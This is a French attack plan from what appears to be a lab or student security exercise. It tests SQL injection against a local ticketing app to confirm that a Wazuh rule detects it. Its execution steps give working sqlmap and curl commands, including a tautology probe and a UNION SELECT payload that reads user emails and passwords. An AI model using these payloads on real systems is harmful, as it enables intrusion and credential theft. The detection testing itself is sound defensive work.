# Attack Plan — Injection SQL

> Statut : ☐ brouillon ☐ **validé par l'équipe** (date : ____, par : ____)

| Champ | Valeur |
|---|---|
| **ID** | AP-02 |
| **Scénario** | Injection SQL |
| **Endpoints ciblés** | `GET /tickets` (params `status`, `priority`, `sort`) · `POST /tickets/search` (champ `search`) |
| **Règle Wazuh visée** | `100200` (niveau 12) — pattern d'injection |
| **MITRE ATT&CK** | `T1190` — Exploit Public-Facing Application |
| **Outils** | `sqlmap`, `curl` |
| **Opérateur** | <nom> |

## 1. Objectif
Prouver l'injection SQL sur les paramètres concaténés dans les requêtes
(`routes/tickets.js`) et vérifier que le payload déclenche la règle `100200`.

## 2. Périmètre
Uniquement `http://localhost:3000`. Base SQLite de test (seed), régénérable.

## 3. Pré-requis — session authentifiée
Ces routes exigent une session (`isAuthenticated`). Récupérer un cookie :
```bash
curl -s -c cookies.txt -o /dev/null \
  -d "email=jdupont@supportdesk.local&password=User_123" \
  http://localhost:3000/login
```

## 4. Hypothèse de détection
Le payload apparaît :
- dans le champ `query` du log pour `GET /tickets?...` (le logger décode `%27` -> `'`),
- dans le champ `body` du log pour `POST /tickets/search`.
> ⚠ Dépendance B : la règle `100200` du sujet inspecte `query`. Pour couvrir
> `/tickets/search`, la règle doit **aussi** inspecter `body`. À acter avec B.

## 5. Étapes d'exécution
```bash
# -- GET /tickets : paramètre sort (injectable, concaténé dans ORDER BY) --
sqlmap -u "http://localhost:3000/tickets?sort=created_at&dir=desc" \
  --cookie="$(cut -f7 cookies.txt | tail -1 | sed 's/^/connect.sid=/')" \
  -p sort --batch --level=2

# -- Sonde manuelle rapide (GET, param status) --
curl -s -b cookies.txt \
  "http://localhost:3000/tickets?status=open'%20OR%20'1'='1"

# -- POST /tickets/search (param search, UNION-based) --
curl -s -b cookies.txt \
  --data-urlencode "search=x' UNION SELECT 1,email,password,4,5,6,7,8,9 FROM users-- -" \
  http://localhost:3000/tickets/search
```

## 6. Critère de succès
- [ ] Preuve d'injection (données renvoyées hors périmètre normal, ou sqlmap confirme).
- [ ] Alerte `100200` niveau 12 avec le payload visible dans le contexte + `T1190`.

## 7. Résultat attendu dans Grafana
Pas forcément de pic de 4xx (l'injection peut renvoyer 200) — la détection repose
sur Wazuh, pas sur les métriques. À souligner en soutenance (métriques vs SIEM).

## 8. Risques / rollback
L'injection peut modifier/lire la DB. Régénérer : supprimer le volume/*.db et
relancer (le seed recrée les données).

## 9. Observations
À reporter dans `attacks/runbooks/02-sqli.md`.
